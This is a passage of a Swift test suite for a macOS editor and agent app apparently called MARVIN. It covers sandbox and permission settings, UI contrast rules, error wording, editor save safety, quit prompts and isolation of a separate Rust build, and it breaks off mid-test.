        runner.expect(find("tsc", allowed: true, path: [tools + "/bin"]), equals: root + "/node_modules/.bin/tsc", "tsc")
        runner.expect(find("mvn", allowed: true, path: []), equals: root + "/mvnw", "mvn")
    }

    runner.test("the yes is for one project and kept in the preferences") {
        runner.expect(!ProjectPrograms.allowed(root, in: defaults), "off by default")
        ProjectPrograms.setAllowed(true, for: root + "/", in: defaults)
        runner.expect(ProjectPrograms.allowed(root, in: defaults), "on")
        runner.expect(!ProjectPrograms.allowed(root + "-2", in: defaults), "another project")
        ProjectPrograms.setAllowed(false, for: root, in: defaults)
        runner.expect(!ProjectPrograms.allowed(root, in: defaults), "off again")
    }

    runner.test("the TypeScript of the project is not taken for the server") {
        let server = tools + "/lib/node_modules/typescript-language-server/lib/cli.mjs"
        file(server)
        runner.expect(ProjectPrograms.typescriptServer(beside: server, root: root, searchPath: []), equals: nil, "none outside")
        let own = tools + "/lib/node_modules/typescript/lib/tsserver.js"
        file(own)
        let found = ProjectPrograms.typescriptServer(beside: server, root: root, searchPath: [])
        runner.expect(found?.hasSuffix("/tools/lib/node_modules/typescript/lib/tsserver.js") == true, "beside the server")
        runner.expect(ProjectPrograms.typescriptServer(beside: server, root: tools, searchPath: []), equals: nil, "inside the project")
    }

    defaults.removePersistentDomain(forName: suite)
    try? fm.removeItem(atPath: base)
}

// MARK: - Command sandbox setting (ADR-0150)

runner.suite("command-sandbox-setting") {
    let dir = FileManager.default.temporaryDirectory.appendingPathComponent("marvin-sandbox-\(UUID().uuidString)")
    let url = dir.appendingPathComponent("sandbox.json")

    runner.test("off without a file, so an untouched install is unchanged") {
        runner.expect(CommandSandboxSetting.load(from: url), equals: CommandSandboxSetting(), "no file")
    }

    runner.test("saves and reads back, dropping what the sidecar would drop") {
        try? CommandSandboxSetting(enabled: true, allowWrite: ["/opt/x", "relative", " ~/y "]).save(to: url)
        runner.expect(CommandSandboxSetting.load(from: url), equals: CommandSandboxSetting(enabled: true, allowWrite: ["/opt/x", "~/y"]), "round trip")
    }

    runner.test("a damaged file reads as on, never silently off") {
        try? Data("{ nope".utf8).write(to: url)
        runner.expect(CommandSandboxSetting.load(from: url).enabled, "damaged")
        try? FileManager.default.removeItem(at: dir)
    }

    runner.test("lives in the data directory, not in a project") {
        let home = URL(fileURLWithPath: "/h")
#if !MARVIN_RUST
        runner.expect(CommandSandboxSetting.fileURL(environment: [:], home: home).path, equals: "/h/.marvin/sandbox.json", "default")
        runner.expect(CommandSandboxSetting.fileURL(environment: ["MARVIN_DATA_DIR": "/d"], home: home).path, equals: "/d/sandbox.json", "override")
#endif
    }
}

// MARK: - The UI standard (ADR-0149)

runner.suite("ui standard") {
    runner.test("every text colour reaches 4.5:1 on every surface, in both appearances") {
        for (name, pair) in UIPalette.textColors {
            for (surfaceName, surface) in UIPalette.surfaces {
                let light = ContrastRatio.ratio(pair.light, surface.light)
                let dark = ContrastRatio.ratio(pair.dark, surface.dark)
                runner.expect(light >= 4.5, "\(name) on \(surfaceName), light: \(String(format: "%.2f", light))")
                runner.expect(dark >= 4.5, "\(name) on \(surfaceName), dark: \(String(format: "%.2f", dark))")
            }
        }
    }

    runner.test("a control's own edge reaches 3:1 on the chrome") {
        runner.expect(ContrastRatio.ratio(UIPalette.controlBorder.light, UIPalette.background.light) >= 3.0, "light")
        runner.expect(ContrastRatio.ratio(UIPalette.controlBorder.dark, UIPalette.background.dark) >= 3.0, "dark")
    }

    runner.test("no text size is below the floor, and the scales only climb") {
        for (name, pt) in UIType.all {
            runner.expect(pt >= UIType.minimum, "\(name) is \(pt) pt")
        }
        runner.expect(UISpacing.scale == UISpacing.scale.sorted(), "spacing ascends")
        runner.expect(PaneTypeScale.minimumPoints, equals: UIType.minimum, "the panes share the floor")
    }

    runner.test("no view sets text below 11 pt") {
        let appDir = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
            .appendingPathComponent("MARVIN")
        let names = ((try? FileManager.default.contentsOfDirectory(atPath: appDir.path)) ?? [])
            .filter { $0.hasSuffix(".swift") && !$0.contains("Snapshot") }
        var sources: [String: String] = [:]
        for n in names {
            sources[n] = (try? String(contentsOf: appDir.appendingPathComponent(n), encoding: .utf8)) ?? ""
        }
        runner.expect(sources.count > 150, "the scan read the sources")
        runner.expect(UIStandardScan.smallTextViolations(in: sources), equals: [], "use a MarvinFont token")
        runner.expect(UIStandardScan.lowContrastViolations(in: sources), equals: [], "use MarvinTheme's text and state colours")
        runner.expect(!UIStandardScan.smallTextViolations(in: ["F.swift": "Text(a)\n    .font(.system(size: 9))"]).isEmpty, "a 9 pt Text is caught")
        runner.expect(!UIStandardScan.smallTextViolations(in: ["F.swift": "Text(a).font(.caption)"]).isEmpty, ".caption is caught")
        runner.expect(UIStandardScan.smallTextViolations(in: ["F.swift": "Image(systemName: a)\n    .font(.system(size: 9))"]).isEmpty, "a small glyph is not text")
        runner.expect(!UIStandardScan.lowContrastViolations(in: ["F.swift": "Text(a).foregroundStyle(.tertiary)"]).isEmpty, ".tertiary is caught")
    }
}

// MARK: - Screen inventory covers every view (ADR-0149)

runner.suite("tool row summary") {
    runner.test("a task list says how far it is, never a bare brace") {
        let todos = [
            ToolSummary.Todo(content: "Read the client", status: "completed"),
            ToolSummary.Todo(content: "Add the retry", status: "in_progress", activeForm: "Adding the retry"),
            ToolSummary.Todo(content: "Test it", status: "pending"),
        ]
        runner.expect(ToolSummary.line(tool: "TodoWrite", fields: [:], todos: todos), equals: "1 of 3 done \u{B7} now: Adding the retry", "running step")
        runner.expect(ToolSummary.line(tool: "TodoWrite", fields: [:], todos: Array(todos.prefix(1))), equals: "1 step done", "one, done")
        runner.expect(ToolSummary.line(tool: "TodoWrite", fields: [:], todos: [todos[0], todos[2]]), equals: "1 of 2 done", "nothing running")
        runner.expect(ToolSummary.line(tool: "TodoWrite", fields: [:]), equals: "cleared the task list", "empty")
    }

    runner.test("known fields, questions, plans, and the fallback") {
        runner.expect(ToolSummary.line(tool: "Bash", fields: ["command": "npm test", "description": "Run tests"]), equals: "npm test", "command first")
        runner.expect(ToolSummary.line(tool: "Agent", fields: ["description": "Find callers", "prompt": "Long brief"]), equals: "Find callers", "subagent")
        runner.expect(ToolSummary.line(tool: "AskUserQuestion", fields: [:], question: "Which store?"), equals: "Which store?", "question")
        runner.expect(ToolSummary.line(tool: "ExitPlanMode", fields: ["plan": "\n# Plan \u{2014} Retry\n1. x"]), equals: "Plan \u{2014} Retry", "plan heading")
        runner.expect(ToolSummary.line(tool: "x", fields: ["scope": "code", "depth": "2", "z": "q"]), equals: "depth: 2, scope: code", "fallback")
        runner.expect(ToolSummary.line(tool: "x", fields: [:]), equals: "", "nothing to say is empty, not a brace")
    }

    runner.test("the badge drops an MCP server prefix only") {
        runner.expect(ToolSummary.badge("mcp__marvin-graph__graph_search"), equals: "graph_search", "mcp")
        runner.expect(ToolSummary.badge("Bash"), equals: "Bash", "built in")
    }
}

runner.suite("screen inventory") {
    runner.test("the declaration scan finds views and skips look-alikes") {
        let src = """
        @MainActor struct Sheet: View {
        private struct Box<Content: View>: View {
        final class Field: NSTextView, NSTextViewDelegate {
        struct Model: Codable {
        // struct Commented: View {
        """
        runner.expect(ScreenInventory.viewTypes(in: src), equals: ["Sheet", "Box", "Field"], "view declarations")
        runner.expect(ScreenInventory.missing(types: ["Sheet", "Box"], inventory: "| Sheet, Toolbox |"), equals: ["Box"], "whole words only")
    }

    runner.test("every view type under macos/MARVIN is named in the inventory") {
        let macos = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let appDir = macos.appendingPathComponent("MARVIN")
        let names = ((try? FileManager.default.contentsOfDirectory(atPath: appDir.path)) ?? [])
            .filter { $0.hasSuffix(".swift") && !$0.contains("Snapshot") }
        let types = names.flatMap {
            ScreenInventory.viewTypes(in: (try? String(contentsOf: appDir.appendingPathComponent($0), encoding: .utf8)) ?? "")
        }
        let doc = (try? String(contentsOf: macos.deletingLastPathComponent()
            .appendingPathComponent("docs/design/screen-inventory.md"), encoding: .utf8)) ?? ""
        runner.expect(types.count > 150, "the scan read the sources (\(types.count) types)")
        runner.expect(!doc.isEmpty, "docs/design/screen-inventory.md is readable")
        runner.expect(ScreenInventory.missing(types: types, inventory: doc), equals: [],
                      "add each of these to docs/design/screen-inventory.md")
    }
}

// MARK: - Status bar and notifications (UI audit, findings 4 and 7)

runner.suite("status bar text") {
    runner.test("a squeezed branch keeps the part that tells branches apart") {
        runner.expect(StatusBarText.branchLabel("main", maxLength: 18), equals: "main", "short")
        runner.expect(StatusBarText.branchLabel("feature/usage-ledger", maxLength: 40), equals: "feature/usage-ledger", "fits")
        runner.expect(StatusBarText.branchLabel("feature/usage-ledger", maxLength: 18), equals: "\u{2026}/usage-ledger", "leaf")
        runner.expect(StatusBarText.branchLabel("marvin/tab/a-very-long-slug-indeed", maxLength: 18),
                      equals: "\u{2026}/a-very-long-slu\u{2026}", "long leaf")
        runner.expect(StatusBarText.branchLabel("abcdefghijklmnopqrstuvwxyz", maxLength: 10), equals: "abcdefghi\u{2026}", "no slash")
    }

    runner.test("every notification kind has its own glyph and word") {
        runner.expect(Set(NotificationKind.allCases.map(\.symbol)).count, equals: NotificationKind.allCases.count, "glyphs")
        runner.expect(Set(NotificationKind.allCases.map(\.spoken)).count, equals: NotificationKind.allCases.count, "words")
        runner.expect(NotificationKind.failure.symbol != NotificationKind.success.symbol, "a failure is not a tick")
    }
}

// MARK: - One readable sentence for any error (UI audit, finding 3)

runner.suite("error text") {
    enum Wrapped: Error {
        case transport(underlying: Error)
        case httpStatus(Int, body: String?)
        case odd(Int)
    }
    struct Said: LocalizedError {
        let text: String
        var errorDescription: String? { text }
    }
    let engine = "MARVIN's engine isn't reachable. Try again in a moment."

    runner.test("a URLError is found through any wrapper") {
        runner.expect(ErrorText.plain(URLError(.cannotConnectToHost)), equals: engine, "bare")
        runner.expect(ErrorText.plain(Wrapped.transport(underlying: URLError(.cannotConnectToHost))), equals: engine, "Swift enum")
        let ns = NSError(domain: "X", code: 1, userInfo: [NSUnderlyingErrorKey:
            NSError(domain: NSURLErrorDomain, code: NSURLErrorCannotConnectToHost)])
        runner.expect(ErrorText.plain(ns), equals: engine, "NSUnderlyingError")
        runner.expect(ErrorText.plain(URLError(.timedOut)), equals: "MARVIN's engine took too long to answer. Try again.", "timeout")
        runner.expect(ErrorText.plain(URLError(.notConnectedToInternet)),
                      equals: "You appear to be offline. Check the network and try again.", "offline")
        let remote = URLError(.cannotFindHost, userInfo: [NSURLErrorFailingURLErrorKey: URL(string: "https://api.github.com/x")!])
        runner.expect(ErrorText.plain(remote), equals: "Couldn't reach api.github.com. Check the network and try again.", "remote host")
        let status = URLError(.badServerResponse, userInfo: [NSLocalizedDescriptionKey: "HTTP 500"])
        runner.expect(ErrorText.plain(status), equals: "MARVIN's engine answered HTTP 500. Try again.", "status")
        runner.expect(ErrorText.plain(CancellationError()), equals: "The request was cancelled.", "cancelled")
    }

    runner.test("no way to open a project keeps a refusal to itself") {
        let views = (try? FileManager.default.contentsOfDirectory(at: EngineSource.root.appendingPathComponent("macos/MARVIN"), includingPropertiesForKeys: nil)) ?? []
        let silent = views.filter {
            let text = (try? String(contentsOf: $0, encoding: .utf8)) ?? ""
            return text.contains("try? await ProjectsService.shared.addProject(") || text.contains("try? await ProjectsService.shared.setActive(")
        }.map(\.lastPathComponent).sorted()
        runner.expect(views.count > 50, "the app's files were read")
        runner.expect(silent, equals: [], "each says why")
        runner.expect(ErrorText.plain(Wrapped.httpStatus(404, body: #"{"error":"MARVIN does not know this project. Open its folder again, then try again."}"#)),
                      equals: "MARVIN does not know this project. Open its folder again, then try again.", "the engine's words")
        runner.expect(ProjectOpenRefusal.title("retry"), equals: "“retry” was not opened", "what")
        runner.expect(ProjectOpenRefusal.reason(isFolder: true) == nil, "a folder")
        runner.expect(ProjectOpenRefusal.reason(isFolder: false) ?? "", equals: "This is a file, not a folder. Open the project's folder.", "a file")
        runner.expect(ProjectOpenRefusal.reason(isFolder: nil) ?? "", equals: "The folder is not there any more.", "nothing")
    }

    runner.test("an error's own sentence is kept, tidied") {
        runner.expect(ErrorText.plain(Said(text: "The branch already exists")), equals: "The branch already exists.", "full stop")
        runner.expect(ErrorText.plain(Said(text: "Can't read file:///Users/someone/x/token.\nstack")),
                      equals: "Can't read ~/x/token.", "no home path, one line")
        runner.expect(ErrorText.plain(Said(text: String(repeating: "word ", count: 80))).count <= 202, "bounded")
    }

    runner.test("an HTTP refusal reads as the route's sentence, else the status") {
        runner.expect(ErrorText.plain(Wrapped.httpStatus(409, body: "{\"error\":\"The disk is full\",\"code\":\"worktree-failed\"}")),
                      equals: "The disk is full.", "sentence")
        runner.expect(ErrorText.plain(Wrapped.httpStatus(500, body: "{\"error\":\"boom\"}")),
                      equals: "MARVIN's engine refused the request (HTTP 500).", "slug")
        runner.expect(ErrorText.plain(Wrapped.httpStatus(404, body: nil)),
                      equals: "MARVIN's engine refused the request (HTTP 404).", "no body")
    }

    runner.test("never a dump") {
        let dumps: [Error] = [
            NSError(domain: "Y", code: -1),
            Wrapped.odd(7),
            Said(text: "Error Domain=Z Code=1 UserInfo={}"),
            Said(text: "The operation couldn’t be completed. (MARVIN.FilesServiceError error 0.)"),
        ]
        for d in dumps { runner.expect(ErrorText.plain(d), equals: ErrorText.fallback, "\(type(of: d))") }
    }
}

runner.suite("TerminalPalette") {
    runner.test("every light ANSI colour is readable text on white") {
        runner.expect(TerminalPalette.light.count, equals: 16, "sixteen colours")
        for (index, colour) in TerminalPalette.light.enumerated() {
            runner.expect(colour.contrastOnWhite >= 4.5, "ANSI \(index): \(colour.contrastOnWhite)")
        }
    }
}

// MARK: - Editor buffer: a failed save must never take the text away

runner.suite("editor buffer") {
    func dirty() -> EditorBuffer {
        var b = EditorBuffer(path: "/p/a.swift", content: "old", mtime: 1, size: 3)
        b.edit("new text")
        return b
    }
    func failed() -> EditorBuffer {
        var b = dirty()
        b.beginSave()
        b.saveFailed("Permission denied.")
        return b
    }

    runner.test("a failed save keeps the editor, the text and the dirty state") {
        let b = failed()
        runner.expect(b.screen == .editor, "the editor stays on screen")
        runner.expect(b.content, equals: "new text", "text kept")
        runner.expect(b.isDirty, "still unsaved")
        runner.expect(b.canEdit, "still editable")
        runner.expect(b.canSave, "Save is still available")
        runner.expect(b.notice?.message.contains("Permission denied.") == true, "the reason is shown")
        runner.expect(b.notice?.action == .retry, "offers to save again")
    }

    runner.test("a second save after the cause is gone succeeds and clears the notice") {
        var b = failed()
        runner.expect(b.canSave, "the second save is allowed")
        b.beginSave()
        b.saveSucceeded(written: b.content, mtime: 2, size: 8)
        runner.expect(b.notice == nil, "notice cleared")
        runner.expect(!b.isDirty, "clean")
        runner.expect(b.mtime == 2, "new mtime")
    }

    runner.test("typing after a failed save keeps the notice until a save works") {
        var b = failed()
        b.edit("newer text")
        runner.expect(b.notice != nil, "still not on disk")
    }

    runner.test("undoing back to what is on disk drops a failed-save notice") {
        var b = failed()
        b.edit("old")
        runner.expect(b.notice == nil, "nothing is unsaved any more")
    }

    runner.test("one save at a time") {
        var b = dirty()
        b.beginSave()
        runner.expect(!b.canStartSave, "a second one would report a false disk change")
        b.saveFailed("Permission denied.")
        runner.expect(b.canStartSave, "free again")
    }

    runner.test("a stale save keeps the text, and only the user can resolve it") {
        var b = dirty()
        b.beginSave()
        b.saveFoundDiskChange()
        runner.expect(b.screen == .editor, "the editor stays on screen")
        runner.expect(b.content, equals: "new text", "text kept")
        runner.expect(b.isDirty && b.canEdit, "unsaved and editable")
        runner.expect(b.canSave, "Overwrite and Save are possible")
        runner.expect(b.notice?.action == .resolve, "leads to reload or overwrite")
        runner.expect(b.notice?.canDismiss == false, "cannot be waved away")
        runner.expect(!b.allowsAutoSave, "auto save never retries over a disk change")
        b.edit("more")
        runner.expect(!b.allowsAutoSave, "not after more typing either")
    }

    runner.test("a failed reload keeps unsaved text") {
        var b = dirty()
        b.reloadFailed("This file does not exist (any more).")
        runner.expect(b.screen == .editor, "the editor stays on screen")
        runner.expect(b.content, equals: "new text", "text kept")
        runner.expect(b.canSave, "Save is still available")
        runner.expect(b.notice?.action == nil, "no one-click reload that drops the text")
    }

    runner.test("a failed load still shows the error and cannot be saved") {
        let b = EditorBuffer.loadFailed(path: "/p/a.swift", message: "The file was not found.")
        runner.expect(b.screen == .loadError("The file was not found."), "error screen")
        runner.expect(!b.canEdit && !b.canSave, "nothing to edit or save")
        runner.expect(b.notice == nil, "no notice strip on the error screen")
    }

    runner.test("a dismissed failure leaves the text unsaved") {
        var b = failed()
        b.dismissNotice()
        runner.expect(b.notice == nil && b.isDirty && b.canSave, "only the strip goes")
    }
}

// MARK: - Unsaved text: never dropped without asking

runner.suite("unsaved text") {
    func buffer(_ path: String, edited: Bool) -> EditorBuffer {
        var b = EditorBuffer(path: path, content: "old", mtime: 1, size: 3)
        if edited { b.edit("new") }
        return b
    }

    runner.test("quit with unsaved files asks: Save All, Cancel, Discard Changes") {
        let p = LeavePrompt.make(unsaved: ["/p/a.swift", "/p/b.swift"], reason: .quit(RunningWork()))
        runner.expect(p?.title ?? "", equals: "Save the changes to 2 files?", "title")
        runner.expect(p?.buttons.map(\.title) ?? [], equals: ["Save All", "Cancel", "Discard Changes"], "buttons")
        runner.expect(p?.buttons.map(\.choice) ?? [], equals: [.saveAll, .cancel, .discard], "choices")
        runner.expect(p?.message.contains("a.swift") == true && p?.message.contains("b.swift") == true, "names them")
    }

    runner.test("one question when a turn is running too") {
        let p = LeavePrompt.make(unsaved: ["/p/a.swift"], reason: .quit(work(turns: 1), systemEnds: true))
        runner.expect(p?.title ?? "", equals: "Save the changes to a.swift?", "unsaved leads")
        runner.expect(p?.message ?? "", equals: "Your changes are lost if you discard them.\n1 tab is working. Quitting stops it.", "and says the turn stops")
        runner.expect(p?.quitsAfter == nil, "unsaved text is never dropped without an answer")
    }

    func work(turns: Int, jobs: Int = 0) -> RunningWork {
        var w = RunningWork()
        for n in 0..<turns { w.add(id: "t\(n)", name: "Turn \(n)", turn: true, waitsOn: nil) }
        for n in 0..<jobs { w.add(id: "j\(n)", name: "Job \(n)", turn: false, waitsOn: "job") }
        return w
    }

    runner.test("quitting asks when any tab works, with Cancel as the default, and never when nothing runs") {
        let p = LeavePrompt.make(unsaved: [], reason: .quit(work(turns: 1)))
        runner.expect(p?.title ?? "", equals: "1 tab is working.", "how many")
        runner.expect(p?.message ?? "", equals: "Turn 0\n\nQuitting stops it.", "which, and what would stop")
        runner.expect(p?.buttons.map(\.title) ?? [], equals: ["Cancel", "Quit"], "Return keeps the work")
        runner.expect(p?.buttons.map(\.choice) ?? [], equals: [.cancel, .quitAnyway], "choices")
        runner.expect(p?.quitsAfter == nil, "a person's own quit waits for the answer")
        runner.expect(LeavePrompt.make(unsaved: [], reason: .quit(work(turns: 7)))?.message ?? "",
                      equals: "Turn 0\nTurn 1\nTurn 2\nTurn 3\nTurn 4\nand 2 more\n\nQuitting stops them.", "many")
        runner.expect(LeavePrompt.make(unsaved: [], reason: .quit(work(turns: 0, jobs: 1)))?.title ?? "", equals: "1 tab has a background job running.", "a job")
        runner.expect(LeavePrompt.make(unsaved: [], reason: .quit(work(turns: 2, jobs: 3)))?.title ?? "",
                      equals: "2 tabs are working and 3 have background jobs running.", "both")
        let ends = LeavePrompt.make(unsaved: [], reason: .quit(work(turns: 1), systemEnds: true))
        runner.expect(ends?.quitsAfter ?? 0, equals: 20, "a shutdown is not held up")
        runner.expect(ends?.message.hasSuffix("Without an answer, MARVIN quits in 20 seconds.") == true, "and the question says so")
        runner.expect(LeavePrompt.make(unsaved: [], reason: .quit(RunningWork())) == nil, "quit")
        runner.expect(LeavePrompt.make(unsaved: [], reason: .quit(RunningWork(), systemEnds: true)) == nil, "shutdown")
        runner.expect(LeavePrompt.make(unsaved: [], reason: .switchProject) == nil, "switch")
    }

    runner.test("what a quit stops: a turn or a background job, each tab once; a wakeup or a question is not work") {
        var w = RunningWork()
        w.add(SessionWatchRowWire.decodeSnapshot(Data(#"""
        {"rows":[{"marvinSessionId":"a","state":"working","title":"Fix the parser","turn":{"turnId":"t"},"waitingOn":{"kind":"job"}},
                 {"marvinSessionId":"b","state":"waiting","title":"Run the tests","waitingOn":{"kind":"job"}},
                 {"marvinSessionId":"c","state":"waiting","waitingOn":{"kind":"wakeup"}},
                 {"marvinSessionId":"d","state":"idle","attention":{"kind":"prose-question","excerpt":"?"}}]}
        """#.utf8)) ?? [])
        runner.expect(w.tabs.map { "\($0.id) \($0.name) \($0.isTurn)" }, equals: ["a Fix the parser true", "b Run the tests false"], "two of four")
        w.add(id: "a", name: "x", turn: true, waitsOn: nil)
        runner.expect(w.tabs.count, equals: 2, "once")
    }

    runner.test("switching project and closing all editors ask too") {
        for reason in [LeaveReason.switchProject, .closeEditors] {
            let p = LeavePrompt.make(unsaved: ["/p/a.swift"], reason: reason)
            runner.expect(p?.buttons.map(\.choice) ?? [], equals: [.saveAll, .cancel, .discard], "asks")
        }
    }

    runner.test("a long list is cut with a count, and equal names show their folder") {
        let many = (1...8).map { "/p/f\($0).swift" }
        let p = LeavePrompt.make(unsaved: many, reason: .switchProject)
        runner.expect(p?.message.contains("and 3 more") == true, "count")
        runner.expect(p?.message.contains("f6.swift") == false, "cut after five")
        let same = LeavePrompt.make(unsaved: ["/p/one/x.ts", "/p/two/x.ts"], reason: .switchProject)
        runner.expect(same?.message.contains("one/x.ts") == true && same?.message.contains("two/x.ts") == true, "told apart")
    }

    runner.test("leaving the editor or the project keeps unsaved buffers") {
        var all = ["/p/a": buffer("/p/a", edited: true), "/p/b": buffer("/p/b", edited: false)]
        all.dropSaved()
        runner.expect(Array(all.keys), equals: ["/p/a"], "only the edited one stays")
        runner.expect(all.unsavedPaths, equals: ["/p/a"], "and is listed")
    }

    runner.test("a deleted file's text is unsaved, and only a click writes it back") {
        var b = buffer("/p/a", edited: false)
        b.beginSave()
        b.saveFoundMissing()
        runner.expect(b.isDirty && b.canSave, "the editor holds the only copy")
        runner.expect(b.notice?.action == .recreate, "offers to write it back")
        runner.expect(b.notice?.canDismiss == false, "cannot be waved away")
        runner.expect(!b.allowsAutoSave, "auto save does not recreate")
        b.edit("old")
        runner.expect(b.isDirty, "undoing does not bring the file back")
        b.reloadFailed("gone")
        runner.expect(b.isDirty && b.notice?.action == .recreate, "a failed reload keeps the offer")
        b.beginSave()
        b.saveFailed("Refused.")
        runner.expect(b.isDirty, "a refused recreate leaves it the only copy")
        b.dismissNotice()
        runner.expect(b.isDirty, "and so does dismissing that")
        b.saveSucceeded(written: "old", mtime: 2, size: 3)
        runner.expect(!b.isDirty && b.notice == nil, "written back")
    }

    runner.test("a renamed file or folder takes its unsaved text along") {
        runner.expect(EditorPaths.moved("/p/a.swift", from: "/p/a.swift", to: "/p/b.swift") ?? "", equals: "/p/b.swift", "file")
        runner.expect(EditorPaths.moved("/p/dir/a.swift", from: "/p/dir", to: "/p/new") ?? "", equals: "/p/new/a.swift", "folder")
        runner.expect(EditorPaths.moved("/p/directory/a", from: "/p/dir", to: "/p/new") == nil, "not a prefix look-alike")
        var b = buffer("/p/a", edited: true)
        b.moved(to: "/p/b")
        runner.expect(b.path == "/p/b" && b.content == "new" && b.isDirty, "text and state kept")
    }

    runner.test("a refused write is one plain sentence, with the raw text kept aside") {
        let cases: [(String, String)] = [
            ("EACCES", "permission"), ("EPERM", "does not allow"), ("EROFS", "read-only"),
            ("ENOSPC", "disk is full"), ("EISDIR", "folder"),
        ]
        for (code, words) in cases {
            let body = #"{"error":"io-error","code":"\#(code)","detail":"Error: \#(code): x, open '/p/a'"}"#
            let text = SaveFailureText.plain(body: body) ?? ""
            runner.expect(text.contains(words) && !text.contains(code), "\(code): \(text)")
        }
        let detailOnly = #"{"error":"io-error","detail":"lstat failed: Error: EACCES: permission denied"}"#
        runner.expect(SaveFailureText.plain(body: detailOnly) != nil, "found in the detail of an older answer")
        runner.expect(SaveFailureText.plain(body: #"{"error":"policy-deny"}"#) == nil, "others are not ours")
        runner.expect(SaveFailureText.raw(body: detailOnly) ?? "", equals: "lstat failed: Error: EACCES: permission denied", "raw kept")
        runner.expect(FilesErrorText.describe(status: 500, body: #"{"error":"io-error","code":"EROFS","detail":"raw"}"#),
                      equals: "This disk or folder is read-only.", "every file route's answer")
        var b = buffer("/p/a", edited: true)
        b.saveFailed("The disk is full.", detail: "ENOSPC raw")
        runner.expect(b.notice?.detail == "ENOSPC raw", "raw text for the tooltip")
    }

    runner.test("a missing file is told apart from other refusals") {
        runner.expect(SaveFailureText.isMissing(status: 404, body: #"{"error":"not-found"}"#), "deleted")
        runner.expect(!SaveFailureText.isMissing(status: 400, body: #"{"error":"symlink-rejected"}"#), "symlink")
        runner.expect(!SaveFailureText.isMissing(status: 404, body: "<html>"), "not our answer")
    }
}

#if MARVIN_RUST
runner.suite("MARVIN Rust, the separate app") {
    let files = FileManager.default
    let root = URL(fileURLWithPath: ProjectOwnership.real(NSTemporaryDirectory()))
        .appendingPathComponent("marvin-rust-app-\(getpid())")
    defer { try? files.removeItem(at: root) }
    let home = root.appendingPathComponent("home")
    func folder(_ name: String) -> String {
        let path = home.appendingPathComponent(name).path
        try? files.createDirectory(atPath: path, withIntermediateDirectories: true)
        return path
    }
    func git(_ arguments: [String]) {
        let p = Process()
        p.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        p.arguments = ["-c", "user.name=t", "-c", "user.email=t@example.invalid"] + arguments
        p.standardOutput = FileHandle.nullDevice
        p.standardError = FileHandle.nullDevice
        try? p.run()
        p.waitUntilExit()
    }
    func foreign(_ path: String) -> String? { ProjectOwnership.foreign(path, home: home.path) }

    runner.test("names apart from the normal app") {
        runner.expect(RustApp.port([:]), equals: 3130, "port")
        runner.expect(RustApp.port(["MARVIN_PORT": "3030", "MARVIN_RUST_PORT": "3030"]), equals: 3130, "never 3030")
        runner.expect(RustApp.dataDir(["MARVIN_DATA_DIR": "/x/.marvin"], home: home).lastPathComponent,
                      equals: ".marvin-rust", "the normal app's variable is not read")
        runner.expect(RustApp.dataDir(["MARVIN_RUST_DATA_DIR": folder(".marvin")], home: home).lastPathComponent,
                      equals: ".marvin-rust", "never the normal data folder")
        let env = RustApp.engineEnvironment(
            ["MARVIN_DATA_DIR": "/x", "MARVIN_PORT": "3030", "MARVIN_CLAUDE_BIN": "/installed", "PATH": "/usr/bin"],
            version: "1", home: home, claude: "/bundled")
        runner.expect(env["MARVIN_DATA_DIR"] == nil, "no inherited data folder")
        runner.expect(env["MARVIN_PORT"] ?? "", equals: "3130", "its port")
        runner.expect(env["MARVIN_RUST_APP"] ?? "", equals: "1", "app mode")
        runner.expect(env["MARVIN_RUST_TURNS"] ?? "", equals: "rust", "turns in Rust")
        runner.expect(env["MARVIN_RUST_CLAUDE"] ?? "", equals: "/bundled", "the bundled claude")
        runner.expect(env["MARVIN_CLAUDE_BIN"] ?? "", equals: "/bundled", "and no installed one")
        let none = RustApp.engineEnvironment(
            ["MARVIN_CLAUDE_BIN": "/installed", "MARVIN_RUST_CLAUDE": "/gone"],
            version: nil, home: home, claude: nil)
        runner.expect(none["MARVIN_RUST_CLAUDE"] == nil && none["MARVIN_CLAUDE_BIN"] == nil, "nothing stands in")
    }

    runner.test("only the claude the build put in the bundle runs") {
        let resources = URL(fileURLWithPath: folder("bundle"), isDirectory: true)
        let bundled = resources.appendingPathComponent("claude").path
        func found(bytes: Int?, override: String? = nil) -> String? {
            RustApp.claudeProgram(resources: resources, bytes: bytes, override: override)
        }
        runner.expect(found(bytes: 10) == nil, "missing")
        _ = FileManager.default.createFile(
            atPath: bundled, contents: Data("#!/bin/sh\n".utf8), attributes: [.posixPermissions: 0o755])
        runner.expect(found(bytes: 10) ?? "", equals: bundled, "the recorded one")
        runner.expect(found(bytes: 11) == nil, "another program")
        runner.expect(found(bytes: nil) == nil, "nothing recorded")
        runner.expect(found(bytes: 10, override: "/no/such") == nil, "a named stand-in that is not there")
        runner.expect(found(bytes: nil, override: "/bin/echo") ?? "", equals: "/bin/echo", "a named stand-in")
    }

    runner.test("a .marvin without the mark is the normal MARVIN's") {
        let theirs = folder("theirs")
        _ = folder("theirs/.marvin")
        runner.expect(foreign(theirs) ?? "", equals: theirs, "itself")
        runner.expect(foreign(folder("theirs/src")) ?? "", equals: theirs, "a subfolder")
        let link = home.appendingPathComponent("link").path
        try? files.createSymbolicLink(atPath: link, withDestinationPath: theirs)
        runner.expect(foreign(link + "/src") ?? "", equals: theirs, "through a link")
        runner.expect(foreign(home.path) != nil, "the home folder")
        runner.expect(foreign(folder("plain")) == nil, "a folder without one")
    }

    runner.test("a linked worktree is judged by its repository, a tab tree by its project") {
        let repo = folder("repo")
        git(["-C", repo, "init", "-q"])
        git(["-C", repo, "commit", "-q", "--allow-empty", "-m", "one"])
        _ = folder("repo/.marvin")
        git(["-C", repo, "worktree", "add", "-q", "../side", "-b", "side"])
        let side = home.appendingPathComponent("side").path
        runner.expect(foreign(side) ?? "", equals: repo, "worktree of theirs")
        files.createFile(atPath: repo + "/.marvin/" + ProjectOwnership.marker, contents: Data())
        runner.expect(foreign(side) == nil, "worktree of ours")
        runner.expect(foreign(folder("repo/.marvin/worktrees/tab-a/.marvin")) == nil, "tab tree")
    }

    runner.test("the copy holds what is committed and cannot push back") {
        let source = folder("app")
        git(["-C", source, "init", "-q"])
        _ = folder("app/.marvin")
        try? "kept".write(toFile: source + "/.marvin/skills.json", atomically: true, encoding: .utf8)
        try? ".env\n".write(toFile: source + "/.gitignore", atomically: true, encoding: .utf8)
        try? "SECRET".write(toFile: source + "/.env", atomically: true, encoding: .utf8)
        git(["-C", source, "add", "."])
        git(["-C", source, "commit", "-q", "-m", "one"])
